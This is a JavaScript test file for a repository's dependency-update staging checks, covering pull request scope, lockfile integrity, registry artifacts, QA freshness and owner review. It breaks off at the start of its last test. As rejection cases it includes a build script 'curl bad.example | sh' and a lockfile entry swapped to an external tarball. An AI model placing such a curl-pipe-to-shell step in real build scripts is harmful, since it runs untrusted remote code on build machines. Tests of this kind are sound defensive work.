import assert from 'node:assert/strict';
import test from 'node:test';
import {
  readStageInputs, selectLatestQaRun, stageUpdate as stageUpdateWithRegistry, verifyComparison, verifyManifest, verifyPullRequest, verifyQaJobs,
  verifyMigrationLock, verifyMigrationManifest, verifyOfficialV4Release, verifyRoutineCoreUpdate, stageApprovalReceipt,
  verifyTypeScriptMigrationConfig, verifyTypeScriptMigrationLock, verifyTypeScriptMigrationManifest, verifyOfficialTypeScript7Release,
  verifyTechnologyMajorManifest, verifyTechnologyMajorLock, verifyOfficialTechnologyReleases,
  verifyRoutineTechnologyMajorUpdate, verifyTechnologyMajorReceipt, assertFreshQaRun, maximumQaAgeMs,
} from './stage-system-update.mjs';
import { verifyRoutineRegistryArtifacts } from './registry-release-evidence.mjs';

const repository = 'dalayonwebsite-continuum/company-portfolio';
const main = 'a'.repeat(40);
const candidate = 'b'.repeat(40);
const previousStage = 'c'.repeat(40);
const candidateTree = 'd'.repeat(40);
const staged = 'e'.repeat(40);
const blob = 'f'.repeat(40);
const other = '1'.repeat(40);
const mainTree = '2'.repeat(40);
const inputs = { number: 17, headSha: candidate, workflowSha: main, reviewedTinaLock: false, actors: ['owner'], runId: 300, runAttempt: 1 };
const workflowId = 200;
const qaTime = Date.now() - 60000;
const qaCreatedAt = new Date(qaTime).toISOString();
const candidateBranch = 'dependabot/npm_and_yarn/tinacms';
const migrationBranch = 'cms-migration/v4-4.0.0';
const v4 = { reviewed: true, packageName: '@tinacms/tinacms', version: '4.0.0' };
const migrationInputs = { ...inputs, migration: v4 };
const integrity = 'sha512-' + 'A'.repeat(86) + '==';
const typescriptVersion = '7.1.2';
const typescriptMigration = { kind: 'typescript-7', reviewed: true, version: typescriptVersion };
const typescriptBranch = 'cms-migration/typescript-7-' + typescriptVersion + '-' + main;
const preparationSha = '3'.repeat(40);
const preparationRun = 400;
const automaticBranch = typescriptBranch + '-auto-' + 'f'.repeat(16);
const automaticReceipt = { mainSha: main, version: typescriptVersion, branch: automaticBranch, preparationSha,
  runId: preparationRun, runAttempt: 1, artifactDigest: 'e'.repeat(64), observationRevision: 'f'.repeat(64) };
const automaticInputs = { ...inputs, number: undefined, migration: { ...typescriptMigration, automatic: true } };
const baseConfig = { extends: 'astro/tsconfigs/strict', include: ['.astro/types.d.ts', '**/*'], exclude: ['dist'] };
const mapperConfig = { ...baseConfig, contentMappers: [{ package: '@astrojs/ts-content-mapper', extensions: ['.astro'] }] };

function pullRequest() {
  return {
    number: 17, state: 'open', merged: false, draft: false, changed_files: 2,
    user: { login: 'dependabot[bot]', type: 'Bot' },
    head: { sha: candidate, ref: candidateBranch, repo: { full_name: repository } },
    base: { sha: main, ref: 'main', repo: { full_name: repository } },
  };
}

function comparison() {
  return {
    status: 'ahead', behind_by: 0, ahead_by: 1, base_commit: { sha: main }, merge_base_commit: { sha: main },
    files: [
      { filename: 'package.json', status: 'modified' },
      { filename: 'package-lock.json', status: 'modified' },
    ],
  };
}

function qaRun(overrides = {}) {
  return {
    id: 100, run_attempt: 1, name: 'System Updates QA', workflow_id: workflowId, event: 'pull_request',
    head_sha: candidate, head_branch: candidateBranch, head_repository: { full_name: repository },
    pull_requests: [{ number: 17, head: { sha: candidate }, base: { ref: 'main', sha: main } }],
    status: 'completed', conclusion: 'success', created_at: qaCreatedAt, ...overrides,
  };
}

function qaJobs() {
  return [{
    name: 'Compatibility and security',
    conclusion: 'success',
    steps: [
      'Verify checked-out revision', 'Install locked dependencies', 'Test the security policy',
      'Test the staging policy', 'Evaluate production and development advisories',
      'Install Chromium for browser checks', 'Run isolated update compatibility tests',
    ].map(name => ({ name, conclusion: 'success' })),
  }];
}

function manifest(version = '^3.15.4') {
  return { name: 'dalayon-website', version: '1.0.0', scripts: { build: 'astro build' }, devDependencies: { tinacms: version } };
}

function tarball(name, version) {
  return `https://registry.npmjs.org/${name}/-/${name.split('/').at(-1)}-${version}.tgz`;
}

const verifyRegistry = (base, proposed) => verifyRoutineRegistryArtifacts(base, proposed,
  async (name, version) => ({ name, version, dist: { tarball: tarball(name, version), integrity } }));
const stageUpdate = (api, input, fetcher, observe, readPublication, registry = verifyRegistry) =>
  stageUpdateWithRegistry(api, input, fetcher, observe, readPublication, registry);

function lockfile(manifest) {
  const root = { name: manifest.name, version: manifest.version, ...Object.fromEntries(
    ['dependencies', 'devDependencies', 'optionalDependencies', 'peerDependencies'].flatMap(field => manifest[field] ? [[field, manifest[field]]] : [])) };
  const packages = { '': root };
  for (const [name, spec] of Object.entries({ ...manifest.dependencies, ...manifest.devDependencies })) {
    const version = spec.replace(/^[~^]/, '');
    packages['node_modules/' + name] = { version, resolved: tarball(name, version), integrity };
  }
  return { name: manifest.name, version: manifest.version, lockfileVersion: 3, packages };
}

function migrationManifest() {
  return { ...manifest(), devDependencies: { [v4.packageName]: v4.version } };
}

function migrationComparison() {
  return { ...comparison(), files: [...comparison().files, { filename: 'tina/config.ts', status: 'modified' },
    { filename: 'tina/plugins/dalayon.ts', status: 'added' }] };
}

function migrationPullRequest() {
  return { ...pullRequest(), changed_files: migrationComparison().files.length,
    user: { login: 'developer', type: 'User' }, head: { ...pullRequest().head, ref: migrationBranch } };
}

function registryRelease(overrides = {}) {
  const release = { name: v4.packageName, version: v4.version,
    dist: { tarball: tarball(v4.packageName, v4.version), integrity }, ...overrides };
  const queries = [];
  const fetcher = async (url, options) => {
    queries.push(url);
    assert.equal(options.redirect, 'error');
    assert.equal(url, 'https://registry.npmjs.org/' + encodeURIComponent(v4.packageName) + '/latest');
    return new Response(JSON.stringify(release), { status: 200 });
  };
  return { fetcher, queries };
}

function typeScriptManifest() {
  return { ...manifest(), dependencies: { astro: '^7.5.3' }, devDependencies: { ...manifest().devDependencies,
    typescript: '^6.0.3', '@astrojs/check': '^0.9.12', '@astrojs/netlify': '^8.3.0' } };
}

function typeScriptProposed(mapper = false) {
  const previous = typeScriptManifest();
  const proposed = { ...previous, devDependencies: { ...previous.devDependencies, typescript: typescriptVersion } };
  if (mapper) {
    delete proposed.devDependencies['@astrojs/check'];
    proposed.devDependencies['@astrojs/ts-content-mapper'] = '0.2.1';
  } else proposed.devDependencies['@astrojs/check'] = '^0.10.0';
  return proposed;
}

function typeScriptRegistryRelease(overrides = {}) {
  const release = { name: 'typescript', version: typescriptVersion, dist: { tarball: tarball('typescript', typescriptVersion), integrity }, ...overrides };
  return async (url, options) => {
    assert.equal(url, 'https://registry.npmjs.org/typescript/latest');
    assert.equal(options.redirect, 'error');
    return new Response(JSON.stringify(release), { status: 200 });
  };
}

function typeScriptOptions(overrides = {}) {
  const options = { ...overrides };
  const mapper = options.mapper !== false;
  const files = [...comparison().files, ...(mapper ? [{ filename: 'tsconfig.json', status: 'modified' }] : [])];
  return { previousManifest: typeScriptManifest(), manifest: typeScriptProposed(mapper),
    pr: { ...pullRequest(), changed_files: files.length, user: { type: 'User', login: 'owner' }, head: { ...pullRequest().head, ref: typescriptBranch } },
    comparison: { ...comparison(), ahead_by: 2, total_commits: 2, commits: [{ sha: preparationSha }, { sha: candidate }], files },
    config: mapper ? mapperConfig : baseConfig, typeScriptMigration: true, ...options };
}

function mockRepository(options = {}) {
  let stageBranch = Object.hasOwn(options, 'previousStage') ? options.previousStage : previousStage;
  let mainReads = 0;
  let stagingReads = 0;
  let runReads = 0;
  const pr = options.pr ?? pullRequest();
  const compare = options.comparison ?? comparison();
  const before = options.previousManifest ?? manifest();
  const after = options.manifest ?? manifest('^3.15.5');
  const treeEntry = path => ({ path, mode: options.packageMode ?? '100644', type: 'blob', sha: blob });
  const calls = [];
  async function request(path, config = {}) {
    calls.push({ path, ...config });
    if (path === '/collaborators/owner/permission') return { permission: options.permission ?? 'admin' };
    if (path === '/git/ref/heads/main') {
      mainReads += 1;
      return { ref: 'refs/heads/main', object: { type: 'commit', sha: options.mainAdvances && mainReads > 1 ? other : main } };
    }
    if (path === '/git/ref/heads/cms-updates') {
      stagingReads += 1;
      if (options.stagingAdvances && stagingReads === 2) stageBranch = other;
      return stageBranch ? { ref: 'refs/heads/cms-updates', object: { type: 'commit', sha: stageBranch } } : null;
    }
    if (path === '/git/ref/heads/' + automaticBranch) return { ref: 'refs/heads/' + automaticBranch, object: { type: 'commit', sha: options.automaticHead ?? candidate } };
    if (path === '/pulls/17') return pr;
    if (path.startsWith('/compare/')) return compare;
    if (path === '/git/commits/' + candidate) return { sha: candidate, tree: { sha: candidateTree },
      ...(options.automatic ? { parents: [{ sha: options.automaticParent ?? preparationSha }],
        message: 'Automatic migration candidate\n\nDALAYON_TYPESCRIPT7_AUTOMATIC_CANDIDATE_V1: ' + JSON.stringify({ ...automaticReceipt, ...options.automaticReceipt }) } : {}) };
    if (path === '/git/commits/' + main) return { sha: main, tree: { sha: mainTree } };
    if (path === '/git/commits/' + preparationSha) return { sha: preparationSha, tree: { sha: options.badPrepTree ? other : mainTree },
      parents: [{ sha: options.badPrepParent ? other : main }], message: 'Prepare TypeScript 7 migration review\n\nDALAYON_TYPESCRIPT7_PREPARATION_V1: ' + JSON.stringify({
        mainSha: main, version: typescriptVersion, tarball: tarball('typescript', typescriptVersion), integrity, observationRevision: 'f'.repeat(64), runId: preparationRun, runAttempt: 1,
        ...(options.automatic ? { mode: 'automatic' } : {}), ...options.preparationReceipt,
      }) };
    if (path === '/git/commits/' + previousStage) return {
      sha: previousStage,
      tree: { sha: options.previousStageMatches ? candidateTree : other },
      parents: [{ sha: main }, ...(options.previousStageMatches ? [{ sha: candidate }] : [])],
      ...(options.previousStageReceipt ? { message: 'Stage System Update PR #17\n\nCandidate: ' + candidate +
        '\nVerified QA run: 100 (attempt 1)\nVerified changed registry artifacts: 1\n' + stageApprovalReceipt(inputs, 'routine', candidate) } : {}),
    };
    if (path === '/git/trees/' + candidateTree) return {
      truncated: false,
      tree: [
        { path: 'package.json', mode: options.packageMode ?? '100644', type: 'blob', sha: blob },
        { path: 'package-lock.json', mode: '100644', type: 'blob', sha: blob },
      ],
    };
    if (path === '/git/trees/' + candidateTree + '?recursive=1') return {
      truncated: false,
      tree: compare.files.filter(file => file.status !== 'removed').map(file => treeEntry(file.filename)),
    };
    if (path === '/git/trees/' + mainTree + '?recursive=1') return {
      truncated: false,
      tree: compare.files.filter(file => file.status === 'removed' || file.status === 'renamed')
        .map(file => treeEntry(file.previous_filename ?? file.filename)),
    };
    if (path === '/contents/package.json?ref=' + main) return JSON.stringify(before);
    if (path === '/contents/package.json?ref=' + candidate) return JSON.stringify(after);
    if (path === '/contents/package-lock.json?ref=' + main) return JSON.stringify(options.previousLock ?? lockfile(before));
    if (path === '/contents/package-lock.json?ref=' + candidate) return JSON.stringify(options.lock ?? lockfile(after));
    if (path === '/contents/tsconfig.json?ref=' + main) return JSON.stringify(baseConfig);
    if (path === '/contents/tsconfig.json?ref=' + candidate) return JSON.stringify(options.config ?? baseConfig);
    if (path === '/actions/workflows/prepare-typescript-7.yml') return { id: 123, name: 'Prepare TypeScript 7 migration', path: '.github/workflows/prepare-typescript-7.yml' };
    if (path === '/actions/workflows/auto-typescript-7.yml') return { id: 123, name: 'Automatic TypeScript 7 migration candidate', path: '.github/workflows/auto-typescript-7.yml' };
    if (path === '/actions/runs/' + preparationRun + '/attempts/1') return { id: preparationRun, run_attempt: 1, workflow_id: 123,
      name: options.automatic ? 'Automatic TypeScript 7 migration candidate' : 'Prepare TypeScript 7 migration', event: options.automatic ? 'workflow_run' : 'workflow_dispatch', head_branch: 'main', head_sha: main,
      head_repository: { full_name: repository }, status: 'completed', conclusion: options.preparationFailed ? 'failure' : 'success' };
    if (path === '/actions/workflows/system-updates.yml') return {
      id: workflowId, name: 'System Updates QA', path: '.github/workflows/system-updates.yml',
    };
    if (path.startsWith('/actions/workflows/system-updates.yml/runs?')) {
      runReads += 1;
      const run = qaRun(options.automatic ? { head_branch: automaticBranch, event: 'workflow_dispatch', pull_requests: [] } : { head_branch: pr.head.ref });
      const runs = options.rerun && runReads > 1 ? [{ ...run, run_attempt: 2 }] : options.runs ?? [run];
      return { total_count: runs.length, workflow_runs: runs };
    }
    if (options.automatic && path === '/actions/runs/' + preparationRun + '/attempts/1/jobs?per_page=100') return { jobs: [{ name: 'Publish guarded review branch', conclusion: options.publicationFailed ? 'failure' : 'success', steps: [
      { name: 'Validate candidate artifact and publish guarded branch', conclusion: 'success' }, { name: 'Upload publication receipt', conclusion: options.publicationFailed ? 'failure' : 'success' },
    ] }] };
    if (/^\/actions\/runs\/\d+\/attempts\/\d+\/jobs\?/.test(path)) return { jobs: options.jobs ?? qaJobs() };
    if (path === '/git/commits' && config.method === 'POST') {
      return { sha: staged, tree: { sha: config.body.tree }, parents: config.body.parents.map(sha => ({ sha })) };
    }
    if (path === '/git/refs' && config.method === 'POST') {
      assert.equal(config.body.ref, 'refs/heads/cms-updates');
      stageBranch = config.body.sha;
      return { ref: config.body.ref, object: { sha: stageBranch } };
    }
    if (path === '/git/refs/heads/cms-updates' && config.method === 'PATCH') {
      assert.equal(config.body.force, false);
      stageBranch = config.body.sha;
      return { ref: 'refs/heads/cms-updates', object: { sha: stageBranch } };
    }
    if (path === '/actions/workflows/system-updates.yml/dispatches' && config.method === 'POST') {
      if (options.dispatchFails) throw new Error('QA dispatch error.');
      return null;
    }
    throw new Error('Unexpected API request ' + path);
  }
  return { request, calls };
}

function writes(api) {
  return api.calls.filter(call => call.method === 'POST' || call.method === 'PATCH');
}

function dispatchEnvironment() {
  return {
    UPDATE_PR: '17', EXPECTED_HEAD_SHA: candidate, REVIEWED_TINA_LOCK: 'false', GITHUB_EVENT_NAME: 'workflow_dispatch',
    GITHUB_REF: 'refs/heads/main', GITHUB_REPOSITORY: repository, GITHUB_SHA: main,
    GITHUB_ACTOR: 'owner', GITHUB_TRIGGERING_ACTOR: 'owner',
    GITHUB_RUN_ID: '300', GITHUB_RUN_ATTEMPT: '1',
  };
}

const technologyMigration = { kind: 'technology-major', reviewed: true };
const technologyInputs = { ...inputs, migration: technologyMigration };

function technologyManifest(astro = '^8.0.0', react = '^20.0.0', adapter = '^8.3.1') {
  const base = typeScriptManifest();
  return { ...base, dependencies: { ...base.dependencies, astro, react },
    devDependencies: { ...base.devDependencies, '@astrojs/netlify': adapter }, overrides: { zod: '4.8.0' } };
}

function technologyCandidate(overrides = {}) {
  const previousManifest = technologyManifest('^7.5.3', '^19.3.1', '^8.3.0');
  const proposedManifest = technologyManifest();
  return { previousManifest, manifest: proposedManifest, ...overrides };
}

function technologyHumanPullRequest() {
  return { ...pullRequest(), user: { login: 'developer', type: 'User' },
    head: { ...pullRequest().head, ref: 'cms-migration/technology-react-20-astro-8' } };
}

function technologyReleases(overrides = {}) {
  const requests = [];
  const fetcher = async (url, options) => {
    requests.push(url);
    assert.equal(options.redirect, 'error');
    assert.equal(options.headers.Authorization, undefined);
    const path = new URL(url);
    assert.equal(path.origin, 'https://registry.npmjs.org');
    const [name, version] = path.pathname.slice(1).split('/').map(decodeURIComponent);
    return new Response(JSON.stringify({ name, version, dist: { tarball: tarball(name, version), integrity }, ...overrides }), { status: 200 });
  };
  return { fetcher, requests };
}

test('major technology reviews require explicit owner confirmation, exact current PR and dependency-only scope', () => {
  const env = { ...dispatchEnvironment(), CANDIDATE_TYPE: 'technology-major', REVIEWED_MIGRATION: 'true' };
  assert.deepEqual(readStageInputs(env), technologyInputs);
  assert.throws(() => readStageInputs({ ...env, REVIEWED_MIGRATION: 'false' }), /Explicit owner review/);
  verifyPullRequest(pullRequest(), technologyInputs, main);
  verifyPullRequest(technologyHumanPullRequest(), technologyInputs, main);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), head: { ...pullRequest().head, ref: 'dependabot/github_actions/actions-checkout-9' } },
    technologyInputs, main), /same-repository npm Dependabot/);
  assert.throws(() => verifyPullRequest({ ...technologyHumanPullRequest(), head: { ...technologyHumanPullRequest().head, ref: 'other/developer' } },
    technologyInputs, main), /CMS|cms-migration/);
  assert.throws(() => verifyPullRequest({ ...technologyHumanPullRequest(), head: { ...technologyHumanPullRequest().head, repo: { full_name: 'outside/repo' } } },
    technologyInputs, main), /same-repository/);
  assert.deepEqual(verifyComparison(comparison(), pullRequest(), main, false, 'technology-major'), ['package.json', 'package-lock.json']);
  for (const filename of ['.github/workflows/system-updates.yml', 'netlify.toml', 'src/editor/Policies.astro', 'tina/tina-lock.json', 'tsconfig.json']) {
    const compare = { ...comparison(), files: [{ filename, status: 'modified' }, { filename: 'package-lock.json', status: 'modified' }] };
    assert.throws(() => verifyComparison(compare, pullRequest(), main, false, 'technology-major'), /manifest and resolved lockfile only/);
  }
});

test('major technology policy verifies exact stable lock versions, protected manifest and official package artifacts', async () => {
  const { previousManifest: before, manifest: after } = technologyCandidate();
  const previousLock = lockfile(before), proposedLock = lockfile(after);
  verifyTechnologyMajorManifest(before, after, technologyMigration);
  const plan = verifyTechnologyMajorLock(before, after, previousLock, proposedLock, pullRequest());
  assert.deepEqual(plan.majors, [{ name: 'astro', from: '7.5.3', to: '8.0.0' }, { name: 'react', from: '19.3.1', to: '20.0.0' }]);
  assert.deepEqual(plan.changes.map(change => change.name), ['@astrojs/netlify', 'astro', 'react']);
  assert.throws(() => verifyRoutineTechnologyMajorUpdate(before, after, previousLock, proposedLock), /direct major/);
  const { fetcher, requests } = technologyReleases();
  const releases = await verifyOfficialTechnologyReleases(plan.changes, proposedLock, fetcher);
  assert.deepEqual(releases.map(release => release.version), ['8.3.1', '8.0.0', '20.0.0']);
  assert.equal(requests.length, 3);
  await assert.rejects(verifyOfficialTechnologyReleases(plan.changes, proposedLock, technologyReleases({ version: '0.0.0' }).fetcher), /exact official/);
  for (const changed of [
    { ...after, scripts: { ...after.scripts, build: 'unsafe' } },
    { ...after, overrides: { zod: '5.0.0' } },
    { ...after, dependencies: { ...after.dependencies, extra: '1.0.0' } },
    { ...after, dependencies: { ...after.dependencies, astro: 'file:../../astro' } },
  ]) assert.throws(() => verifyTechnologyMajorManifest(before, changed, technologyMigration), /beyond|overrides/);
  const tamperedLock = structuredClone(proposedLock);
  tamperedLock.packages['node_modules/astro'].resolved = 'https://external.invalid/astro.tgz';
  assert.throws(() => verifyTechnologyMajorLock(before, after, previousLock, tamperedLock, pullRequest()), /registry packages/);
  const swappedArtifact = structuredClone(proposedLock);
  swappedArtifact.packages['node_modules/typescript'].integrity = 'sha512-' + 'B'.repeat(86) + '==';
  assert.throws(() => verifyTechnologyMajorLock(before, after, previousLock, swappedArtifact, pullRequest()), /different package artifact/);
  assert.throws(() => verifyTechnologyMajorLock(after, before, proposedLock, previousLock, pullRequest()), /major approval versions/);
  assert.throws(() => verifyTechnologyMajorLock(before, before, previousLock, previousLock, pullRequest()), /major approval versions/);
  assert.throws(() => verifyTechnologyMajorReceipt([{ name: 'astro', from: '7.5.3', to: '8.0.0-beta.1' }]), /major approval versions/);
});

test('initial TinaCMS and TypeScript migration guards cannot be bypassed by the generic route', () => {
  const { previousManifest: before, manifest: after } = technologyCandidate();
  for (const [name, version] of [['tinacms', '4.0.0'], ['typescript', '7.1.2']]) {
    const proposed = { ...after, devDependencies: { ...after.devDependencies, [name]: version } };
    assert.throws(() => verifyTechnologyMajorLock(before, proposed, lockfile(before), lockfile(proposed), technologyHumanPullRequest()), /dedicated reviewed migration path/);
  }
  const transitive = lockfile(after);
  transitive.packages['node_modules/@tinacms/tinacms'] = { version: '4.0.0',
    resolved: tarball('@tinacms/tinacms', '4.0.0'), integrity };
  assert.throws(() => verifyTechnologyMajorLock(before, after, lockfile(before), transitive, technologyHumanPullRequest()), /dedicated reviewed migration path/);
  const previouslyMigrated = { ...before, devDependencies: { ...before.devDependencies, tinacms: '4.0.0', typescript: '7.1.2' } };
  const futureCompiler = { ...after, devDependencies: { ...after.devDependencies, tinacms: '5.0.0', typescript: '8.0.0' } };
  assert.throws(() => verifyTechnologyMajorLock(previouslyMigrated, futureCompiler, lockfile(previouslyMigrated), lockfile(futureCompiler), pullRequest()),
    /developer-reviewed technology migration branch/);
  const approved = verifyTechnologyMajorLock(previouslyMigrated, futureCompiler, lockfile(previouslyMigrated), lockfile(futureCompiler), technologyHumanPullRequest());
  assert.equal(approved.majors.find(change => change.name === 'typescript').to, '8.0.0');
});

test('exact reviewed major dependency candidate stages only after registry, QA and owner safeguards', async () => {
  const api = mockRepository(technologyCandidate({ pr: technologyHumanPullRequest() }));
  const registry = technologyReleases();
  const result = await stageUpdate(api, technologyInputs, registry.fetcher);
  assert.equal(result.stagedSha, staged);
  assert.equal(registry.requests.length, 6);
  const receipt = writes(api)[0].body.message.split('\n').find(line => line.startsWith('DALAYON_STAGE_APPROVAL_V1: '));
  const approved = JSON.parse(receipt.slice('DALAYON_STAGE_APPROVAL_V1: '.length));
  assert.equal(approved.kind, 'technology-major');
  assert.deepEqual(approved.majorVersions, [{ name: 'astro', from: '7.5.3', to: '8.0.0' }, { name: 'react', from: '19.3.1', to: '20.0.0' }]);
  assert.deepEqual(writes(api).map(call => call.path), ['/git/commits', '/git/refs/heads/cms-updates', '/actions/workflows/system-updates.yml/dispatches']);
  const unreviewed = mockRepository(technologyCandidate());
  await assert.rejects(stageUpdate(unreviewed, inputs), /direct major/);
  assert.deepEqual(writes(unreviewed), []);
  for (const options of [{ permission: 'write' }, { runs: [qaRun({ conclusion: 'failure' })] }, { mainAdvances: true },
    { comparison: { ...comparison(), files: [{ filename: 'package.json', status: 'modified' }, { filename: '.github/workflows/system-updates.yml', status: 'modified' }] } },
    { packageMode: '120000' }]) {
    const bad = mockRepository(technologyCandidate(options));
    await assert.rejects(stageUpdate(bad, technologyInputs, technologyReleases().fetcher), undefined, JSON.stringify(options));
    assert.ok(writes(bad).every(call => call.path === '/git/commits'), 'An unsafe candidate must not advance staging.');
  }
  const changedEvidence = mockRepository(technologyCandidate());
  let checked = 0;
  const normal = technologyReleases().fetcher, changed = technologyReleases({ dist: { integrity, tarball: 'https://registry.npmjs.org/wrong/-/wrong-1.0.0.tgz' } }).fetcher;
  await assert.rejects(stageUpdate(changedEvidence, technologyInputs, (...args) => (++checked > 3 ? changed : normal)(...args)), /exact official/);
  assert.ok(writes(changedEvidence).every(call => call.path === '/git/commits'));
});

test('accepts only explicit main-branch dispatches with an exact candidate SHA', () => {
  assert.deepEqual(readStageInputs(dispatchEnvironment()), inputs);
  assert.throws(() => readStageInputs({ ...dispatchEnvironment(), GITHUB_REF: 'refs/heads/cms-updates' }), /main only/);
  assert.throws(() => readStageInputs({ ...dispatchEnvironment(), GITHUB_EVENT_NAME: 'pull_request' }), /main only/);
  assert.throws(() => readStageInputs({ ...dispatchEnvironment(), EXPECTED_HEAD_SHA: 'abc' }), /40-character/);
  assert.throws(() => readStageInputs({ ...dispatchEnvironment(), UPDATE_PR: '17&force=true' }), /positive/);
});

test('TypeScript 7 staging requires separate owner review of the exact prepared branch and target', () => {
  const env = { ...dispatchEnvironment(), CANDIDATE_TYPE: 'typescript-7', EXPECTED_TYPESCRIPT_VERSION: typescriptVersion, REVIEWED_MIGRATION: 'true' };
  assert.deepEqual(readStageInputs(env).migration, typescriptMigration);
  assert.throws(() => readStageInputs({ ...env, REVIEWED_MIGRATION: 'false' }), /Explicit review/);
  assert.throws(() => readStageInputs({ ...env, EXPECTED_TYPESCRIPT_VERSION: '7.1.2-next' }), /exact stable/);
  const candidateInputs = { ...inputs, migration: typescriptMigration };
  verifyPullRequest(typeScriptOptions().pr, candidateInputs, main);
  for (const ref of [migrationBranch, 'cms-migration/typescript-7-' + typescriptVersion + '-' + other]) {
    const pr = typeScriptOptions().pr;
    assert.throws(() => verifyPullRequest({ ...pr, head: { ...pr.head, ref } }, candidateInputs, main), /prepared branch/);
  }
  assert.throws(() => verifyPullRequest(pullRequest(), candidateInputs, main), /human-authored/);
});

test('coordinated TypeScript migration permits only official diagnostics and preserves protected files and scope', async () => {
  const previous = typeScriptManifest();
  const proposed = typeScriptProposed(true);
  const official = await verifyOfficialTypeScript7Release(typescriptMigration, typeScriptRegistryRelease());
  verifyTypeScriptMigrationManifest(previous, proposed, typescriptMigration);
  verifyTypeScriptMigrationConfig(baseConfig, mapperConfig, proposed);
  verifyTypeScriptMigrationLock(lockfile(previous), proposed, lockfile(proposed), typescriptMigration, official);
  verifyTypeScriptMigrationConfig(baseConfig, baseConfig, typeScriptProposed(false));
  assert.throws(() => verifyRoutineCoreUpdate(lockfile(previous), lockfile(proposed), previous, proposed), /TypeScript major migration/);
  for (const modified of [{ ...proposed, scripts: { build: 'true' } }, { ...proposed, overrides: { 'ts-api-utils': '2.5.0' } },
    { ...proposed, devDependencies: { ...proposed.devDependencies, typescript: '^7.1.2' } },
    { ...proposed, devDependencies: { ...proposed.devDependencies, tinacms: '3.15.5' } },
    { ...proposed, devDependencies: { ...proposed.devDependencies, '@astrojs/ts-content-mapper': '^0.2.1' } }]) {
    assert.throws(() => verifyTypeScriptMigrationManifest(previous, modified, typescriptMigration));
  }
  assert.throws(() => verifyTypeScriptMigrationConfig(baseConfig, { ...mapperConfig, exclude: ['src'] }, proposed), /diagnostic coverage/);
  const { pr, comparison: compared } = typeScriptOptions();
  assert.equal(verifyComparison(compared, pr, main, false, 'typescript-7').length, 3);
  for (const path of ['scripts/qa-update.mjs', '.github/workflows/system-updates.yml', 'src/editor/SystemUpdatesApp.astro']) {
    const files = [...compared.files.slice(0, 2), { filename: path, status: 'modified' }];
    assert.throws(() => verifyComparison({ ...compared, files }, pr, main, false, 'typescript-7'), /protected files/);
  }
});

test('an exact prepared TypeScript migration passes protected staging and receives fresh QA only after all review guards', async () => {
  const candidateInputs = { ...inputs, migration: typescriptMigration };
  const api = mockRepository(typeScriptOptions());
  const observe = async () => ({ target: typescriptVersion, state: 'review', prepareAllowed: true });
  const result = await stageUpdate(api, candidateInputs, typeScriptRegistryRelease(), observe);
  assert.equal(result.stagedSha, staged);
  assert.match(writes(api)[0].body.message, /Stage TypeScript 7 Migration PR/);
  assert.match(writes(api)[0].body.message, /"kind":"typescript-7"/);
  assert.match(writes(api)[0].body.message, /"typescriptVersion":"7.1.2"/);
  assert.deepEqual(writes(api).at(-1).body, { ref: 'cms-updates', inputs: { expected_head_sha: staged } });
  for (const options of [{ permission: 'write' }, { preparationFailed: true }, { badPrepTree: true }, { badPrepParent: true },
    { preparationReceipt: { version: '7.0.3' } }, { config: { ...mapperConfig, exclude: ['src'] } }, { mainAdvances: true },
    { runs: [qaRun({ head_branch: typescriptBranch, conclusion: 'failure' })] }, { packageMode: '120000' }]) {
    const bad = mockRepository(typeScriptOptions(options));
    await assert.rejects(stageUpdate(bad, candidateInputs, typeScriptRegistryRelease(), observe), undefined, JSON.stringify(options));
    assert.ok(writes(bad).every(call => call.path !== '/git/refs/heads/cms-updates' && call.path !== '/git/refs'), JSON.stringify(options));
  }
  const waiting = mockRepository(typeScriptOptions());
  await assert.rejects(stageUpdate(waiting, candidateInputs, typeScriptRegistryRelease(), async () => ({ target: typescriptVersion, state: 'waiting', prepareAllowed: false })), /upstream TypeScript compatibility/);
  assert.deepEqual(writes(waiting), []);
});

test('requires an open, same-repository Dependabot PR with the reviewed head', () => {
  verifyPullRequest(pullRequest(), inputs, main);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), draft: true }, inputs, main), /open and ready/);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), user: { login: 'developer', type: 'User' } }, inputs, main), /Dependabot/);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), head: { ...pullRequest().head, sha: other } }, inputs, main), /head changed/);
  assert.throws(() => verifyPullRequest({ ...pullRequest(), base: { ...pullRequest().base, sha: other } }, inputs, main), /current main/);
});

test('requires latest main ancestry and only the allowed file paths', () => {
  assert.deepEqual(verifyComparison(comparison(), pullRequest(), main, false), ['package.json', 'package-lock.json']);
  assert.throws(() => verifyComparison({ ...comparison(), behind_by: 1 }, pullRequest(), main, false), /ancestor/);
  const changed = comparison();
  changed.files[0].filename = '.github/workflows/system-updates.yml';
  assert.throws(() => verifyComparison(changed, pullRequest(), main, false), /outside/);
  const schema = comparison();
  schema.files.push({ filename: 'tina/tina-lock.json', status: 'modified' });
  const pr = { ...pullRequest(), changed_files: 3 };
  assert.throws(() => verifyComparison(schema, pr, main, false), /schema lock changes/);
  assert.equal(verifyComparison(schema, pr, main, true).length, 3);
});

test('permits existing dependency version changes but rejects manifest source and script changes', () => {
  verifyManifest(manifest(), manifest('^3.15.5'));
  assert.throws(() => verifyManifest(manifest(), { ...manifest(), scripts: { build: 'curl bad.example | sh' } }), /beyond existing/);
  assert.throws(() => verifyManifest(manifest(), manifest('git+https://example.com/repo')), /beyond existing/);
  assert.throws(() => verifyManifest(manifest(), { ...manifest(), devDependencies: { tinacms: '^3.15.5', injected: '1.0.0' } }), /beyond existing/);
});

test('rejects older green results when the latest matching QA is still running or has failed', () => {
  const newest = qaRun({ id: 101, status: 'in_progress', conclusion: null, created_at: new Date(qaTime + 30000).toISOString() });
  assert.throws(() => selectLatestQaRun([qaRun(), newest], pullRequest(), workflowId, main), /latest System Updates QA/);
  assert.throws(() => selectLatestQaRun([qaRun(), { ...newest, status: 'completed', conclusion: 'failure' }], pullRequest(), workflowId, main), /latest System Updates QA/);
  assert.throws(() => selectLatestQaRun([qaRun({ pull_requests: [] })], pullRequest(), workflowId, main), /latest System Updates QA/);
  assert.throws(() => selectLatestQaRun([qaRun({ pull_requests: [{ number: 17, head: { sha: candidate }, base: { ref: 'main', sha: other } }] })], pullRequest(), workflowId, main), /different main/);
  assert.equal(selectLatestQaRun([qaRun()], pullRequest(), workflowId, main).id, 100);
});

test('requires fresh QA and advisory evidence on the exact candidate before staging', () => {
  const now = Date.now();
  const stale = new Date(now - maximumQaAgeMs - 60000).toISOString();
